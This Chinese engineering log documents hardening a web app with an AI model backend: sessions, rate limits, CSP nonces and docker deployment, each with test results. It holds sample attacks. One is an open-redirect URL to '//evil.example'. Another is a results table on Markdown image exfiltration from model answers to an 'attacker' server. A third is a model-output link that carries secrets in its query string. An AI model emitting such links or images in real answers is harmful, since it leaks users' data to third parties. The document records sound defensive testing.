# 第 19 周 产品集成与作品集打磨

复审块和任务拆分在大纲第 19 周。产品代码在 `apps/codebase-intel`（后端）和 `apps/web`（前端）。

## 1. 19a 登录与按用户的身份（2026-12-15）

开工前已同步语雀小记: 0 篇新的。

### 1.1 做了什么

- 后端 `Accounts`：用户表（scrypt 哈希，n=2^14、r=8、p=1，16 MB 内存，本机一次约 48 ms）+ 会话表（`cis_<id>_<secret>`，只存 SHA-256，8 小时过期，登出即作废）。
  `/v1/auth/login` 不需要凭证，按用户名限流（一次最多 5 次，每分钟补 10 次）；`/v1/auth/logout`、`/v1/auth/me`
- 会话和 API Key 走同一个鉴权依赖：`cis_` 开头查会话表，`cik_` 开头查 key 表；限流桶 API Key 每个 key 一个，会话每个**用户**一个（同一用户开两个浏览器共用）
- 用户只能用命令行添加：`add-user`，密码从不回显的终端或 stdin 读，不经过命令行参数（`ps` 能看到别人进程的参数）
- BFF 不再持有任何 key：登录路由把后端签发的 token 放进 `ci_session`（HttpOnly、SameSite=Lax、Secure），页面拿不到 token；
  每个请求从 cookie 里取出来转发。后端返回 401 时 BFF 删掉 cookie，服务端组件跳登录页
- `proxy.ts`：非 GET 请求的 `Origin` 必须是本站，否则 403（没有 Origin 也拒）；没有 cookie 时页面跳 `/login?next=...`、API 返回 401
- 访问日志加了 `ts` 字段（原来没有时间，量不了请求频率）

### 1.2 结果

| 检查 | 结果 |
|---|---|
| pytest（新增 10 个，`test_accounts.py`） | 全部 86 个通过 |
| Playwright（新增 auth 3 个 + 1 个回归，原 7 个改为登录后跑） | 12 个通过 |
| 数据库里有没有明文密码 / 会话 secret | 都没有 |
| 不存在的用户 vs 密码错误 | 状态码和提示完全相同 |
| 登出后把旧 cookie 塞回浏览器 | 401 |
| 页面 JS `document.cookie` | 读不到 `ci_session` |
| 跨站 Origin / 没有 Origin 的 POST | 都是 403 |
| 一个用户把限流桶用光 | 同一用户的第二个会话也 429，另一个用户 200（第 18 周共用 key 时是所有人 429） |

### 1.3 发现

1. **`request.nextUrl.origin` 不是浏览器看到的来源。** `next start -H 127.0.0.1 -p 18299` 下，Host 头是 `127.0.0.1:18299`，
   `nextUrl.origin` 却是 `http://localhost:18299`。第一版拿它比 Origin，所有同站 POST（包括登录）都被判成跨站。
   改成用 Host 头拼出本站来源，反向代理改写 Host 时用 `APP_ORIGIN` 显式配置
2. **按用户限流后，原来的端到端测试撞上了 429。** 第 18 周的 e2e 是关着鉴权跑的。打开后量了 7 个流程的后端请求（假模型、自动化操作，比真人快）：
   22 秒 68 次（每分钟约 183 次），任意 10 秒最多 38 次；一次页面浏览约 5 次后端调用（任务详情、事件流、反馈、任务列表、`/auth/me`）。
   给 API 客户端定的桶（一次 20、每分钟 60）大约只够 4 次快速的页面浏览。会话单独一个桶：一次 60、每分钟 300（环境变量可调）
3. **停止按钮的 bug：** 撞上 429 时"停止"请求失败，按钮一直停在"正在停止..."、不能再按，任务照样跑完（e2e 里看到的是 succeeded 而不是 cancelled）。
   改成失败时恢复按钮并提示可以再试；回归测试用 `page.route` 让第一次 cancel 返回 429，改之前失败、改之后通过
4. **Secure cookie 在 http://127.0.0.1 上可以用。** 设了 Secure 的会话 cookie 在 Chrome 148 里照常保存和发送（127.0.0.1 / localhost 算安全来源），
   所以 e2e 和生产一样带 Secure。别的主机名走 http 时按规则会被丢掉，没有实测

### 1.4 没做的 / 局限

- 第 18 周的实验脚本（`src/week18_frontend/stack.py` 等）是按"BFF 持有 key"写的。19b 已把 `stack.py` 改成先登录、把 cookie 传给浏览器脚本
  （`render.mjs` 已跟着改；其余 `*.mjs` 还是新开一个不带 cookie 的浏览器上下文，重跑前要同样改）
- 浏览器直连后端的 EventSource（18b 的对照方案）仍要用 stream token；BFF 路径不受影响
- 按用户名限流可以被用来锁定别人（一分钟）；按 IP 限流在 BFF 后面没有意义（所有请求都来自 BFF），要可信的 `X-Forwarded-For` 才行
- 会话是绝对过期（8 小时），没有"活跃就续期"

### 1.5 检查题参考答案

1. ① 后端要信任 BFF 说的"我代表谁"，BFF 被攻破就能冒充任何用户；② 后端只信任自己签发的会话，BFF 被攻破也只能拿到当时经过它的那些会话。② 的信任面小，按用户限流也是自然结果
2. 能：在页面里以用户身份发请求（同源、自动带 cookie），读页面上已经显示的内容。不能：把 token 拿走在别处用（会话离开这个浏览器就用不了，登出即作废）
3. SameSite 是浏览器的 cookie 规则，各浏览器、各版本有差异（例如顶层导航的 GET、旧浏览器不支持），Origin 检查是服务端自己做的判断，两层互不依赖。
   `nextUrl.origin` 在 `next start -H 127.0.0.1` 下报的是 localhost，和浏览器发来的 Origin 永远对不上
4. API Key 是 32 字节随机数，无法猜，快哈希也没法反推；密码空间小，被拿到哈希后可以离线用字典逐个试，慢哈希让每次尝试贵几万倍
5. 不检查的话，`/login?next=https://钓鱼站` 登录后就把用户送到钓鱼站（开放跳转）。`//evil.example` 以 / 开头，但浏览器把它当成"同协议的另一个主机"

## 2. 19b CSP 与安全响应头（2026-12-15）

开工前已同步语雀小记: 0 篇新的。

### 2.1 做了什么

- `proxy.ts`：每个页面生成一个 nonce，CSP 写进请求头（Next 渲染时给自己的脚本加 nonce）和响应头。策略：
  `default-src 'self'`、`script-src 'self' 'nonce-…' 'strict-dynamic'`、`style-src 'self' 'nonce-…'`、`img-src 'self'`、`connect-src 'self'`、
  `object-src 'none'`、`frame-src 'none'`、`base-uri 'self'`、`form-action 'self'`、`frame-ancestors 'none'`；https 下再加 `upgrade-insecure-requests`
- `next.config.ts`：`X-Content-Type-Options: nosniff`、`Referrer-Policy: strict-origin-when-cross-origin`、`Permissions-Policy`（关掉摄像头、麦克风、定位等）、
  `Cross-Origin-Opener-Policy: same-origin`、`X-Frame-Options: DENY`（给不认识 frame-ancestors 的旧浏览器）；原来已经关了 `X-Powered-By`
- e2e：新增响应头检查；产品的 8 个流程每个结束时检查 0 个 CSP 违规

### 2.2 结果

18d 的攻击表（同一份回答、同一个"攻击者"服务器），生产构建 + CSP：

| 渲染配置 | 18d 攻击者收到的请求（无 CSP） | 19b（有 CSP） | DOM 里的 img | 浏览器拦下的 |
|---|---|---|---|---|
| react-markdown（本项目配置） | 0 | 0 | 0 | 无 |
| streamdown（本项目配置） | 0 | 0 | 0 | 无 |
| react-markdown 默认 | 2 | **0** | 2 | 2 个 img-src（Markdown 图片、引用式图片） |
| streamdown 默认 | 3 | **0** | 3 | 3 个 img-src（多一个原始 HTML 的 img） |

默认配置照样把 `<img>` 放进了页面，是浏览器按 CSP 拒绝了请求。两层防护各自都能挡住图片外带。

e2e 13 个全部通过，所有流程 0 个 CSP 违规（包括源码页的代码高亮、流式渲染、审批卡、上传）。

### 2.3 发现

1. **加上 CSP 后"退出登录"坏了。** 登出路由用 `Response.redirect(new URL("/login", request.url))`，而 `request.url` 是 `http://localhost:...`（和 19a 的 `nextUrl.origin` 同一个问题），
   重定向到了另一个来源。`form-action 'self'` 也管表单提交之后的重定向，浏览器停在原页面。19a 没发现是因为没有 CSP 时浏览器照样跟过去，
   测试只检查了路径 `/login`、没检查主机。改成相对地址 `Location: /login`（curl 确认：改前 `http://localhost:18299/login`，改后 `/login`），
   未登录跳转也改成按本站来源拼地址；测试改成连主机一起检查，并确认登出后 cookie 被删掉
2. **找一个"旧的 next 进程"耽误了一次。** 手动验证时 `pkill -f "next start ..."` 没杀掉服务：`next start` 起的进程名是 `next-server (v16…)`，命令行里没有 `next start`，
   旧构建一直占着端口，新构建起不来，看到的还是旧行为。按端口查（`ss -ltnp`）才找到

### 2.4 局限

- 只在生产构建下测；开发模式要 `'unsafe-eval'`（已按 NODE_ENV 加），没测
- CSP 管不到用户主动点击的外链：模型输出 `[详情](https://攻击者/?q=机密)`，用户一点数据就出去了。现在的渲染只给外链加了 noopener，没有"即将离开本站"的确认
- 没接 CSP 违规上报（`report-to`）：上线后浏览器拦了什么，服务端不知道

### 2.5 检查题参考答案

1. 渲染配置在"生成 DOM"这一层：不把危险的东西放进页面；CSP 在"浏览器发请求 / 执行脚本"这一层：页面里有了也不执行、不请求。
   换渲染库、改配置、库出漏洞都会让第一层失守（表里两个默认配置就是），第二层不受影响
2. 攻击者能看到页面源码，固定的 nonce 等于没有；每次请求一个新的随机值，注入的内容来不及知道。静态页面在构建时就生成好了，没有"这次请求"，也就没法带上这次的 nonce
3. 登出后的重定向地址是 localhost（`request.url` 报错了主机），`form-action 'self'` 管提交后的重定向，浏览器拒绝跟过去。19a 没有 CSP，浏览器照样跟过去，测试又只看路径不看主机
4. 用户点击的外链（导航不受 `img-src`、`connect-src` 管）；把机密写进回答让用户自己复制出去；CSS 之类的通道已被 `style-src` 和渲染配置挡住

## 3. 19c 部署：前端镜像 + docker compose + 通用的模型配置（2026-12-15）

开工前已同步语雀小记: 0 篇新的。

### 3.1 部署和模型的定位（2026-12-15 和用户确认）

- 自托管，docker compose 单机一条命令起来；不上 k8s：任务、会话、限流桶在 SQLite 和进程内存里，只能单副本
- 产品不提供模型服务；部署的人在服务端配模型和 key，网页用户不选模型、不填 key（在网页里收别人的 key，服务端就要加密保存别人的密钥）
- 开源后别人要能用：原来只认百炼 / 方舟 / SCNet 和本机 Ollama，embedding 只认百炼。现在加了通用的 `openai/<模型名>`
  （`OPENAI_BASE_URL` + `OPENAI_API_KEY`，思考开关不猜，`OPENAI_EXTRA_BODY` 自己加），embedding 用 `EMBEDDING_BASE_URL`，重排用 `RERANK_MODEL`；
  原来的平台保留成预设，行为和缓存都不变（不设这些变量时走原来的路径）

### 3.2 做了什么

- `apps/web/Dockerfile`：两阶段，`node:22-slim`（按 digest 固定），`output: "standalone"`，最终镜像只有 `server.js` + 用到的 12 个包 + 静态文件，`node` 用户运行，健康检查访问 `/login`。
  npm 镜像源是构建参数，只在构建阶段用：`docker history` 和镜像文件里都没有公司地址
- `apps/compose.yaml`：api + web 两个服务；只发布前端端口（默认 127.0.0.1:3000），后端只在内部网络；三个命名卷（数据、仓库、缓存）；
  两个服务都是只读根文件系统、`cap_drop: ALL`、`no-new-privileges`、`init`、`restart: unless-stopped`；web 等 api 健康后才启动
- `apps/.env.example`：每个变量的用途、四个平台的预设写法；`.env` 加进了 `.gitignore`
- e2e 和 `stack.py` 改成跑 standalone 服务器（镜像里跑的就是它；`next start` 在 standalone 配置下会警告"does not work"）

### 3.3 结果

| 检查 | 结果 |
|---|---|
| 镜像大小 | api 465 MB，web 290 MB（基础镜像 227 MB） |
| 只用本机 Ollama、三个云平台的 key 全部清空（`openai/qwen3:4b-instruct-2507`、nomic embedding） | 影响分析题答对：`Client.request`（771 行）、`Client.stream`（827 行），3 次模型调用，4,958 prompt token，CPU 上 1,060 秒 |
| compose 里真实模型（百炼 deepseek-v4.1-flash-1214）：加用户 → 经 BFF 登录 → 影响分析任务 | succeeded，11.5 秒，160 个事件；真浏览器登录后首页 0 个 CSP 违规，cookie 是 Secure + HttpOnly（http://127.0.0.1 上照常可用） |
| 任务中途在容器里 kill -9 uvicorn，5 次 | 5/5：容器按 restart 策略拉起（约 7.8 秒到健康），任务从 checkpoint 接着跑完（事件里有 `resume`）；客户端用 Last-Event-ID 重连，和服务端存的公开事件比 0 丢 0 重 |
| `docker compose kill -s KILL api` | 不会被拉起（Exited 137），手动停止不算崩溃 |
| `docker compose down` 再 `up` | 11 个任务一个不少，httpx 仓库仍是 ready |
| pytest / Playwright | 88 / 13 通过；停止相关的测试在机器忙时重复 5 遍全过 |

### 3.4 发现

1. **容器里所有登录都是 403。** compose 写的是 `APP_ORIGIN: ${APP_ORIGIN:-}`，没设置时传进去的是空字符串；`proxy.ts` 用的 `process.env.APP_ORIGIN ?? ...`
   只在 undefined 时取后面的值，于是"本站来源"变成了空字符串，任何 Origin 都对不上。本机 `next start` 没有这个变量，所以测不出来。
   改成 `||`，`BACKEND_URL` 的两处同样改了
2. **e2e 的"停止"测试在机器忙的时候不稳。** 后台跑着 Ollama（CPU 600%+）时，假模型的任务在点击停止之前就跑完了，测到的是 succeeded。
   给假模型加了"问题里带 `[slow]` 就慢 10 倍"，停止相关的测试用它；接着又暴露出键盘测试留下了一个没停的慢任务，占着"每人同时 2 个任务"的名额，
   后面的测试提交时被 429，页面不跳转。键盘测试最后用回车按下停止并确认 cancelled。改完后在 Ollama 满载时重复 5 遍 16/16 通过
3. **本机 Ollama 默认只听 127.0.0.1**，容器通过 `host.docker.internal` 访问不到；所以"只用 Ollama"那组是在宿主机上直接跑的，
   compose 里用 Ollama 要让它听 0.0.0.0（写进了 `.env.example`），没有实测

### 3.5 局限

- 没有 https：Secure cookie 在 http://127.0.0.1 上能用，换成局域网地址要么前面加 https 反向代理、要么 `SESSION_COOKIE_SECURE=0`（不推荐）
- 新部署第一次用内置的 httpx 仓库，要克隆它并给全部文档算 embedding；这次验收为了不重复花额度，把本机已有的向量拷进了缓存卷
- 只实测了百炼和本机 Ollama 两种配置；OpenAI 官方接口的写法在 `.env.example` 里只是示例
- 健康检查每 10 秒一次，访问日志里会有一行 `/health`

### 3.6 检查题参考答案

1. 模型服务要钱也要担责（滥用、内容）；在网页里收用户的 key，服务端就要加密保存别人的密钥，泄露的责任在我们。自托管 + 部署的人自己配 key 是开源工具的常见做法
2. 任务状态和事件在本机 SQLite，会话和限流桶在 SQLite / 进程内存，后台任务在进程内的线程池里跑。多副本时请求落到另一台就看不到任务、限流各算各的；
   要先把任务和事件搬到共享数据库（PostgreSQL），限流和会话搬到 Redis 一类的共享存储，后台任务改成独立的 worker
3. 在容器里 kill -9 uvicorn（tini 的子进程），容器因进程退出而退出，restart 策略按"崩溃"处理把它拉起来。`docker kill` 被当成手动停止，`unless-stopped` 不会拉起
4. compose 传进来的 `APP_ORIGIN` 是空字符串，`??` 不把空字符串当成"没有"，本站来源变成空串；本机没有这个变量，走的是 undefined 分支
5. 每个平台的思考开关写法不同（`enable_thinking`、`thinking.type`、`think`、`reasoning_effort`），猜错了有的平台报 400、有的静默忽略；
   通用平台默认什么都不发，让知道自己平台的人用 `OPENAI_EXTRA_BODY` 写上
